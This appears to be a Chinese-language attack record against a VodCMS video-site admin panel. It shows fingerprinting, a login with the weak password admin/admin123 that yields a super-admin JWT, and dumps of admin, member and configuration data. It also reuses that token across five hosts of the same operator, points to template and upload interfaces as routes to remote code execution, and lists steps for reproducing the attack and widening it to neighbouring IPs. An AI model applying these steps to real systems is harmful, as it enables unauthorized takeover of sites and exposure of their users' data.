# VodCMS「映界影视」:8088 后台弱凭据验证 → 超管 JWT

## 指纹
```
GET /admin/ HTTP/1.1
Host: <TARGET>:8088
->
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 741

<title>VodCMS 管理后台</title>
<script type="module" src="/admin/assets/index--yF7sucX.js"></script>
```
前端 bundle 内可见 `baseURL = '/admin-api/v1'` 与 `login({username,password})`。

## 弱凭据登录
```
POST /admin-api/v1/auth/login HTTP/1.1
Host: <TARGET>:8088
Content-Type: application/json;charset=UTF-8

{"username":"admin","password":"admin123"}
->
HTTP/1.1 200 OK
{"code":0,"msg":"success","data":{
  "admin":{"id":1,"username":"admin","nickname":"超级管理员",
           "passwordHash":"<REDACTED>"},
  "token":"<REDACTED_JWT_HS384>",
  "menus":[ ... 128 项 ... ]
}}
```
- 算法 HS384，payload 形如 `{"sub":"1","type":"admin","exp":<ts>}`。
- 无验证码、无 CSRF token、无失败计数/锁定；失败统一 `{"code":1,"msg":"账号或密码错误"}`。

## 权限面复核（Bearer）
```
GET /admin-api/v1/system/admins?page=1&size=5
Authorization: Bearer <token>
->
{"code":0,"data":{"list":[{"id":1,"username":"admin","nickname":"超级管理员","status":1}],"total":1}}

GET /admin-api/v1/member?page=1&size=2
Authorization: Bearer <token>
->
{"code":0,"data":{"list":[
  {"id":9,"username":"m16316024901","passwordHash":null,"mobile":null,"points":15,"balance":0.00},
  {"id":8,"username":"i16390m1","passwordHash":null,"mobile":null}],
  "total":9}}

GET /admin-api/v1/config/site
Authorization: Bearer <token>
->
{"code":0,"data":{"site_name":"映界影视","site_title":"MARKTITLE-XYZ",
                   "site_url":"http://localhost:8080","template_dir":"youku", ...}}
```

## 阴性对照（必做，防假 200）
- 不带 token 访问 `/admin-api/v1/auth/menus`、`/admin-api/v1/dashboard`、`/admin-api/v1/config`、`/admin-api/v1/admin/me`、`/admin-api/v1/v3/api-docs`、`/admin-api/v1/actuator/env` → 全部 **401 / 86B**，证明鉴权链真的在工作。
- 7 组错误口令（admin/admin、admin/123456、admin/admin888、admin/Admin@123、admin/xpayb123、admin/xpayb@2026、admin/vodcms）→ 全部 200 `{"code":1,"msg":"账号或密码错误"}`，仅 `admin/admin123` 返回 code=0。

## 多节点共用后端
同运营方 5 台主机 `.234/.235/.236/.237/.238` 的 :8088 为同一套部署：
- 同一口令在 .235 与 .238 均 200，且返回的 `admin.loginTime` 完全一致；
- .235 签发的 token 在 .236/.237/.238 调 `GET /admin-api/v1/system/admins` 均 200（total=1）。
→ **一处命中 = 5 台站点的管理面读权限**；拿到写接口时同样是 5 台一起受影响。

## 本次边界与未验证线索
- 实际取到：管理员清单、会员台账（9 条，passwordHash/mobile 为 null）、会员组、站点全量配置。
- 未取到：PII、资金、密钥（`config/pay|sms|email|weixin` 均为空配置）。
- 未验证（仅接口存在性，勿当成结论）：后台的模板管理、采集源、附件管理接口在此类 CMS 上常见为代码/文件落地面，本次约束内未触及，后续如需 RCE 方向应从这三处入手并单独取证。

## 复现要点
1. 全部请求直连：`curl --noproxy '*'`，否则代理页会伪造 200。
2. 先做阴性对照（401 + 错误口令），再下"弱凭据成立"的结论。
3. 同网段/同运营方的其他 IP 同端口都要试 token 复用，这是扩大战果最快的一步。